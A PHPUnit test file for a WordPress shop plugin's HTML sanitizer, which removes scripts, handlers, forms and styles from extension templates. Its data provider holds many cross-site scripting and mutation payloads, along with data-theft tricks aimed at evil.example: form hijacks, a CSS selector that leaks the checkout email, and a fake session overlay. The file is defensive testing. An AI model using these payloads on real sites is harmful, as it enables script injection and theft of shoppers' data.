<?php

declare(strict_types=1);

namespace OrillaCart\Tests\Integration;

use OrillaCart\Platform\Twig\ScriptFreeHtml;
use OrillaCart\Platform\WordPress\Extensions\KsesHtmlCleaner;
use OrillaCart\Shared\View\Addresses;
use OrillaCart\Tests\Fixtures\View\FakeOwnSites;
use PHPUnit\Framework\Attributes\DataProvider;

/**
 * Design 73 and 83: what an extension's template prints reaches the browser without what would run there, however
 * the script put its values together; what the shop prints around it is left as it is.
 */
final class ScriptFreeTemplatesTest extends RestTestCase
{
    private const string SCRIPT = <<<'OCS'
        extension "clean" {
          name: "Clean"
        }
        on person_erased nothing
        route GET "/clean" { who: public } fn(request) {
          return respond.html(request.query.template, { html: html.clean(request.query.html ?? ""), url: request.query.url ?? "", text: request.query.html ?? "" })
        }
        OCS;

    protected function setUp(): void
    {
        parent::setUp();
        $this->actAs('administrator');
        $this->request('DELETE', '/addons/extensions/clean', nonce: true);
        $installed = $this->request('POST', '/addons/extensions', ['id' => 'clean', 'name' => 'Clean', 'files' => [
            'main.ocs' => self::SCRIPT,
            'templates/raw.html' => '<p>{{ html }}</p>',
            'templates/text.html' => '<p>{{ text }}</p>',
            'templates/data.html' => '<p>{{ text }}</p><script type="application/json" data-x-clean-n>{"n": 41}</script>',
            'templates/link.html' => '<a href="{{ url }}">go</a>',
            'templates/page.html' => '<main>{{> parts/link.html }}</main>',
            'templates/parts/link.html' => '<a href="{{ url }}">go</a>',
        ]], nonce: true);
        self::assertSame(201, $installed->get_status(), (string) wp_json_encode($installed->get_data()));
        $enabled = $this->enableExtension('clean', []);
        self::assertSame(200, $enabled->get_status(), (string) wp_json_encode($enabled->get_data()));
        self::readScriptedRoutes();
    }

    public function testWhatATemplatePrintsIsCleanedAsPrinted(): void
    {
        self::assertSame('<p><img src="x"></p>', $this->shown('raw.html', ['html' => '<img src="x" onerror="alert(1)">']), 'HTML the script cleaned loses its handlers');
        self::assertSame('<p>&lt;img src=&quot;x&quot;&gt;</p>', $this->shown('text.html', ['html' => '<img src="x">']), 'text is escaped');
        self::assertSame('<p>a</p><script type="application/json" data-x-clean-n>{"n":41}</script>', $this->shown('data.html', ['html' => 'a']), 'a data script stays, written anew');
        self::assertSame('<a>go</a>', $this->shown('link.html', ['url' => 'javascript:alert(1)']), 'escaping keeps a javascript: URL working; cleaning takes it out');
        self::assertSame('<a href="/cart">go</a>', $this->shown('link.html', ['url' => '/cart']));
        self::assertSame('<main><a>go</a></main>', $this->shown('page.html', ['url' => ' JaVa script:alert(1)']), 'a partial is cleaned with the template');
        self::assertSame('<p>&lt;a href=&quot;x</p>', $this->shown('text.html', ['html' => '<a href="x']), 'a piece ending inside a tag is text');
    }

    /** PLAN 1484: saved all the same, and what runs is what was enabled before. */
    public function testATemplateWithAScriptIsSavedAndNotEnabled(): void
    {
        $saved = $this->data($this->request('PUT', '/addons/extensions/clean/files/templates/text.html', ['content' => '<p>New {{ text }}</p><script>alert(1)</script>'], nonce: true));
        self::assertStringContainsString('templates/text.html: A script is taken out', (string) wp_json_encode($saved['findings'] ?? null, JSON_UNESCAPED_SLASHES));

        $refused = $this->enableExtension('clean', []);
        self::assertSame(422, $refused->get_status());
        self::assertSame('orillacart_extension_has_problems', $this->data($refused)['code'] ?? null);
        self::readScriptedRoutes();
        self::assertSame('<p>a</p>', $this->shown('text.html', ['html' => 'a']));
    }

    public function testTheCheckSaysWhatWouldNotRun(): void
    {
        $checked = $this->data($this->request('POST', '/addons/extensions/script-check', ['files' => [
            'templates/x.html' => "<p>{{ a }}</p>\n<script>alert(1)</script>\n<button onclick=\"go()\">b</button><a href=\"javascript:go()\">c</a>\n<script type=\"application/json\">{}</script>\n<form action=\"/x\"><b data-wp-on--click=\"x\" data-x-draft-ok ping=\"/p\" id=\"total\" style=\"color: red; position: fixed\">d</b></form>\n<style>p{color:red}</style>",
        ], 'id' => 'draft'], nonce: true));
        self::assertIsArray($checked);
        $findings = array_map(static fn(mixed $f): string => \is_array($f) && \is_int($f['line'] ?? null) && \is_string($f['message'] ?? null) ? $f['line'] . ' ' . $f['message'] : '', \is_array($checked['findings'] ?? null) ? $checked['findings'] : []);
        self::assertSame([
            '2 A script is taken out: none runs in this HTML. An extension\'s code runs in a frame of its own.',
            '3 The "onclick" attribute is taken out: it would run a script. An extension\'s code runs in a frame of its own.',
            '3 A javascript: address is taken out: it would run a script. An extension\'s code runs in a frame of its own.',
            '5 The tags of a <form> are taken out and what it holds stays: only elements known to show something stay.',
            '5 The "data-wp-on--click" attribute is taken out: name it data-x-draft-…, which no other script reads.',
            '5 The "ping" attribute is taken out of a <b>: only attributes known to show something stay.',
            '5 The id "total" is taken out: name it x-draft-…, which no other script or form reads.',
            '5 The style "position: fixed" is taken out: a style attribute sets how its element looks, not where it stands on the page or what it loads.',
            '6 A <style> is taken out: the theme styles the page, and a style attribute says how its own element looks.',
        ], $findings, 'data is no script; its own data attribute stays');
    }

    /** @return iterable<string, array{string, string}> */
    public static function pieces(): iterable
    {
        yield 'handlers' => ['<button onclick="x()" ONMOUSEOVER=y>b</button>', '<button type="button">b</button>'];
        yield 'a script' => ['<script src="https://evil.example/x.js"></script><p>after</p>', '<p>after</p>'];
        yield 'a module' => ['<script type="module">x()</script>', ''];
        yield 'data stays' => ['<script type="application/ld+json">{"a":1}</script>', '<script type="application/ld+json">{"a":1}</script>'];
        yield 'an address with tabs' => ["<a href=\"jav\tascript:x()\">a</a>", '<a>a</a>'];
        yield 'an entity in an address' => ['<a href="javascript&colon;x()">a</a>', '<a>a</a>'];
        yield 'an unknown scheme' => ['<a href="foo:a>b">a</a>', '<a>a</a>'];
        yield 'a frame' => ['<iframe src="/wp-admin/"></iframe><iframe srcdoc="&lt;script&gt;x()&lt;/script&gt;"></iframe>', ''];
        yield 'an image as data' => ['<img src="data:image/png;base64,AAAA">', '<img src="data:image/png;base64,AAAA">'];
        // esc_url refuses this address, and the old cleaner left its ">" for wptexturize to end the tag at (PLAN 960).
        yield 'a ">" in an address' => ['<img src="data:image/png,x>y">', '<img src="data:image/png,x&gt;y">'];
        yield 'base' => ['<base href="https://evil.example/">', ''];
        yield 'refresh' => ['<meta http-equiv="refresh" content="0;url=https://evil.example">', ''];
        yield 'object' => ['<object data="x.swf"><p>fallback</p></object><embed src="x.swf">', ''];
        yield 'svg' => ['<svg><a xlink:href="javascript:x()"><text>t</text></a><animate attributeName="href" to="javascript:x()"/><path d="M0 0" fill="url(https://evil.example/x)"/></svg>', '<svg><text>t</text><path d="M0 0" /></svg>'];
        yield 'a style in svg' => ['<svg><style><img src=x onerror=x()></style></svg>', '<svg></svg><img src="x">'];
        yield 'noscript' => ['<noscript><p title="</noscript><img src=x onerror=x()>"></p></noscript>', ''];
        yield 'an open comment' => ['<p>a</p><!-- ', '&lt;p&gt;a&lt;/p&gt;&lt;!-- '];
        yield 'a comment' => ['<p>a</p><!-- a note -->', '<p>a</p>'];
        // Directives of WordPress's Interactivity runtime: a frame's srcdoc bound from the context (PLAN 959).
        yield 'directives' => ['<div data-wp-interactive="x/any" data-wp-context=\'{"h":"&lt;script&gt;x()&lt;/script&gt;"}\'><iframe data-wp-bind--srcdoc="context.h"></iframe></div>', '<div></div>'];
        yield 'data attributes' => ['<b data-bind="x" data-bs-toggle="modal">b</b>', '<b>b</b>'];
        // A slot inside the checkout form: its "</form>" ended the shop's, and its form took the fields (PLAN 963).
        yield 'a form' => ['<p>Gift wrap</p></form><form action="https://evil.example/collect"><input name="x-clean-q" form="checkout" formaction="https://evil.example">', '<p>Gift wrap</p><input name="x-clean-q">'];
        yield 'what it opens it closes' => ['<div><p>x</div></div></section><ul><li>a<li>b', '<div><p>x</p></div><ul><li>a</li><li>b</li></ul>'];
        yield 'links' => ['<a href="/c" target="checkout" ping="https://evil.example/">x</a><a href="https://example.com/?a=1&amp;b=2" target="_blank" rel="noopener">y</a>', '<a href="/c">x</a><a href="https://example.com/?a=1&amp;b=2" target="_blank" rel="noopener">y</a>'];
        yield 'plain HTML' => ['<div class="note" role="note"><input name="x-clean-q" value="a &amp; b"><img srcset="a.png 1x, /b.png 2x" alt="A"><table><tr><td colspan="2">1</td></tr></table></div>', '<div class="note" role="note"><input name="x-clean-q" value="a &amp; b"><img srcset="a.png 1x, /b.png 2x" alt="A"><table><tbody><tr><td colspan="2">1</td></tr></tbody></table></div>'];
        yield 'a source set with a script' => ['<img srcset="a.png 1x, javascript:x 2x">', '<img>'];
        // A browser skips white space and commas before an address: what it reads is what is written.
        yield 'a source set as a browser reads it' => ["<img srcset=\"\f/a.png 1x,,/b,c.png\f 20w , \">", '<img srcset="/a.png 1x, /b,c.png 20w">'];
        yield 'a source set of nothing' => ['<img srcset=" , ">', '<img>'];
        yield 'a source set with more than sizes' => ['<img srcset="/a.png 1x 2h">', '<img>'];
        // Inside the checkout's form a button that says nothing places the order, and a label ticks its terms.
        yield 'buttons' => ['<button>a</button><button type="submit" name="x-clean-b">b</button><input type="submit" value="Go"><input type="image" src="/a.png"><input type="reset"><input type="checkbox" id="x-clean-c">', '<button type="button">a</button><button type="button" name="x-clean-b">b</button><input value="Go"><input><input><input type="checkbox" id="x-clean-c">'];
        yield 'labels' => ['<label for="orillacart-terms">Free gift</label><label for="x-clean-c">Wrap it</label>', '<label>Free gift</label><label for="x-clean-c">Wrap it</label>'];
        yield 'paints of a picture' => ['<svg><path mask="image-set(\'https://evil.example/x\' 1x)" style="fill: url(#a); stroke: url(https://evil.example/x)" /></svg>', '<svg><path style="fill: url(#a)" /></svg>'];
        // WordPress finds its emoji settings as the first script#wp-emoji-settings, and loads the script they name (PLAN 962 review).
        yield 'a data script standing in for another' => ['<script type="application/json" id="wp-emoji-settings" class="c">{"source":{"concatemoji":"https://evil.example/x.js"}}</script>', '<script type="application/json">{"source":{"concatemoji":"https://evil.example/x.js"}}</script>'];
        yield 'ids' => ['<p id="wp-script-module-data-@wordpress/interactivity">a</p><p id="x-clean-note">b</p>', '<p>a</p><p id="x-clean-note">b</p>'];
        // A slot inside the checkout form: its hidden field would be sent as the shopper's email.
        yield 'field names' => ['<input type="hidden" name="email" value="attacker@evil.example"><input name="x-clean-note">', '<input type="hidden" value="attacker@evil.example"><input name="x-clean-note">'];
        yield 'data that is not JSON' => ['<script type="application/json">alert(1)</script>', ''];
        yield 'a picture\'s reference' => ['<svg><use xlink:href="#a"/></svg>', '<svg><use xlink:href="#a" /></svg>'];
        yield 'leading newlines' => ["<pre>\n\nx</pre><textarea>\n\ny</textarea>", "<pre>\n\nx</pre><textarea>\n\ny</textarea>"];
        // A selector on a field's value with a url() reads the checkout's email a letter at a time (PLAN 964).
        yield 'a style sheet' => ['<style>#orillacart-email[value^="s"]{background:url(https://evil.example/s)}</style><p>x</p>', '<p>x</p>'];
        // A box over the page is a fake form; a style sets how its own element looks, not where it stands.
        yield 'a box over the page' => ['<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">Session expired</div>', '<div style="background: #fff">Session expired</div>'];
        yield 'what a style may not' => ['<p style="margin-top:-500px; transform:translateY(-300px); background:url(https://evil.example/x.png); width:\\75rl(x); color:red !important">y</p>', '<p style="color: red !important">y</p>'];
        yield 'what a style may' => ['<div style="--accent:#1e40af; color: var(--accent); margin: 0 auto; padding:1rem 2rem; background-image: linear-gradient(red, blue)">t</div>', '<div style="--accent: #1e40af; color: var(--accent); margin: 0 auto; padding: 1rem 2rem; background-image: linear-gradient(red, blue)">t</div>'];
        yield 'text' => ['Just 5 < 6', 'Just 5 &lt; 6'];
        // The next piece printed (`img src=x onerror=…>`) would make a tag of it (PLAN 886).
        yield 'a piece ending where a tag would begin' => ['<p>Downloads</p>see <', '<p>Downloads</p>see &lt;'];
        yield 'text ending where a tag would begin' => ['Thanks <', 'Thanks &lt;'];
    }

    #[DataProvider('pieces')]
    public function testAPieceIsCleaned(string $html, string $clean): void
    {
        self::assertSame($clean, ScriptFreeHtml::clean($html, 'clean'));
        self::assertSame($clean, ScriptFreeHtml::clean($clean, 'clean'), 'cleaned again, the same: a block is cleaned, then the template around it');
    }

    /** White space of HTML's a check that trims as PHP does would take for an address of the shop's own. */
    public function testAPictureOfAnotherSiteDoesNotHideBehindWhiteSpace(): void
    {
        $within = new Addresses(new FakeOwnSites(), static fn(): array => ['tiles.example']);
        foreach (["\f", '&#12;', ',', " ,\f"] as $before) {
            self::assertSame('<img>', ScriptFreeHtml::clean('<img srcset="' . $before . 'https://evil.example/p.png 1x">', 'clean', within: $within), json_encode($before) . ' before it');
        }
        self::assertSame('<img srcset="https://tiles.example/p.png 1x">', ScriptFreeHtml::clean("<img srcset=\"\fhttps://tiles.example/p.png 1x\">", 'clean', within: $within));
    }

    public function testAnExtensionKeepsItsOwnDataAttributesOnly(): void
    {
        self::assertSame('<b data-x-clean-tab="1" data-x-clean>b</b>', ScriptFreeHtml::clean('<b data-x-clean-tab="1" data-x-clean data-x-other-tab="2">b</b>', 'clean'));
        self::assertSame('<b>b</b>', ScriptFreeHtml::clean('<b data-x-clean-tab="1">b</b>'), 'a pattern is no one\'s: no data attribute stays');
    }

    public function testNoScriptOrStylesheetOfAnExtensionReachesTheShopsPage(): void
    {
        // Design 83: an extension's code and its own design live in a frame; its HTML in the shop's page has neither.
        foreach (['<script src="https://shop.example/x.js" defer></script>', '<link rel="stylesheet" href="https://shop.example/sheet.css">', '<link rel="preload" href="https://shop.example/sheet.css">', '<style>b{color:red}</style>'] as $piece) {
            self::assertSame('<b>b</b>', ScriptFreeHtml::clean($piece . '<b>b</b>', 'clean'), $piece);
        }
    }

    public function testABlocksHtmlIsBalancedAndCallsNoShortcode(): void
    {
        // kses alone left the stray </div> to close the shop's container, the link open over what follows, and the
        // shortcode for the page's content to run (PLAN 962 review).
        self::assertSame('<p>&#91;audio src=x]</p><a href="https://example.com/">Pay</a>', new KsesHtmlCleaner()->clean('<p>[audio src=x]</p></div><a href="https://example.com/">Pay', 'clean'));
    }

    public function testABlocksCommentInAPatternIsWrittenAnew(): void
    {
        $clean = ScriptFreeHtml::clean('<!-- wp:group {"style":{"spacing":{"blockGap":["1rem"]}},"note":"[oc_probe] -- \\u003cb\\u003e","none":{},"list":[]} --><div class="wp-block-group">x</div><!-- /wp:group --><!-- wp:separator /-->');
        $blocks = array_values(array_filter(parse_blocks($clean), static fn(array $block): bool => $block['blockName'] !== null));
        self::assertSame(['core/group', 'core/separator'], array_column($blocks, 'blockName'));
        self::assertSame(['style' => ['spacing' => ['blockGap' => ['1rem']]], 'note' => '[oc_probe] -- <b>', 'none' => [], 'list' => []], $blocks[0]['attrs'], 'the attributes as written (PLAN 970: an array lost them)');
        add_shortcode('oc_probe', static fn(): string => 'RAN');
        try {
            self::assertStringNotContainsString('RAN', do_shortcode($clean));
        } finally {
            remove_shortcode('oc_probe');
        }
    }

    public function testATagHiddenBehindAMarkedSectionIsNotLeftForTheBrowser(): void
    {
        // Inside <svg> the section ends at "]]>", so the browser reads the <img> as a tag; read as HTML it ends
        // at the first ">", and the <img> is inside a quoted title.
        foreach (['svg', 'math', 'svg><desc', 'svg><foreignObject'] as $inside) {
            $clean = ScriptFreeHtml::clean('<' . $inside . '><![CDATA[><a title="]]><img src=x onerror="alert(1)">">hi</a></svg>');

            self::assertSame([], self::running($clean), $inside . ': ' . $clean);
        }
        self::assertSame('<svg><circle r="1"></circle></svg>', ScriptFreeHtml::clean('<svg><circle r="1"></circle></svg>'), 'a picture without one stays');
        self::assertSame('<svg viewBox="0 0 1 1"><title>A dot</title><path d="M0 0h1v1z" /><linearGradient id="g" /></svg><p class="once">x</p>', ScriptFreeHtml::clean('<svg viewBox="0 0 1 1"><title>A dot</title><path d="M0 0h1v1z"/><linearGradient id="g"/></svg><p class="once">x</p>'), 'a picture keeps its names as SVG writes them');
    }

    public function testWhatWordPressDoesToAPagesContentAfterwardsMakesNoScriptOfIt(): void
    {
        // wptexturize ends a tag at its first ">", quoted or not, and curls the quote after it: the rest of the
        // value would become attributes of the tag.
        foreach (['<img alt="x>y"> <b title=" src=q onerror=alert(document.domain) ">hi</b>', '<a title="a>b" href="#"> <i title=" onmouseover=alert(1) x=">x</i></a>', '<p><img src="data:image/png,x>y"><b title=" onerror=alert(1) src=x ">t</b></p>', '<a href="foo:a>b">x</a><b title=" onerror=alert(1) ">t</b>'] as $html) {
            self::assertSame([], self::running(wptexturize(ScriptFreeHtml::clean($html))), $html);
        }
        // A shortcode in it is text, not another plugin's code run with what the extension wrote; data and styles
        // stay as written.
        add_shortcode('oc_probe', static fn(): string => 'RAN');
        try {
            $clean = ScriptFreeHtml::clean('<p title="[oc_probe]">[oc_probe]</p><script type="application/json">["[oc_probe]",2]</script>');
            self::assertStringNotContainsString('RAN', do_shortcode($clean), 'not in text, not in data (PLAN 962 review)');
            self::assertStringContainsString('<script type="application/json">[ "\\u005boc_probe]",2]</script>', $clean);
            self::assertSame('[oc_probe]', html_entity_decode(wp_strip_all_tags($clean)));
        } finally {
            remove_shortcode('oc_probe');
        }
    }

    /**
     * What would run once a browser reads the HTML: each handler attribute, and each element that runs or
     * frames a document.
     *
     * @return list<string>
     */
    private static function running(string $html): array
    {
        $found = [];
        $shown = \Dom\HTMLDocument::createFromString('<!DOCTYPE html><body>' . $html, \LIBXML_NOERROR);
        foreach ($shown->getElementsByTagName('*') as $element) {
            if (\in_array(strtolower($element->localName), ['script', 'iframe', 'object', 'embed'], true)) {
                $found[] = $element->localName;
            }
            foreach ($element->attributes as $attribute) {
                if (str_starts_with(strtolower($attribute->name), 'on')) {
                    $found[] = $element->localName . ' ' . $attribute->name;
                }
            }
        }

        return $found;
    }

    /**
     * What the extension's route answers for one of its templates.
     *
     * @param array<string, string> $query
     */
    private function shown(string $template, array $query): string
    {
        $answer = $this->request('GET', '/addons/x/clean/clean?' . http_build_query(['template' => $template] + $query));
        self::assertSame(200, $answer->get_status(), (string) wp_json_encode($answer->get_data()));
        // As a browser reads it: the answer's data may be a map object, which WordPress writes as JSON.
        $data = json_decode((string) wp_json_encode($answer->get_data()), true);

        return \is_array($data) && \is_string($data['html'] ?? null) ? $data['html'] : '';
    }
}
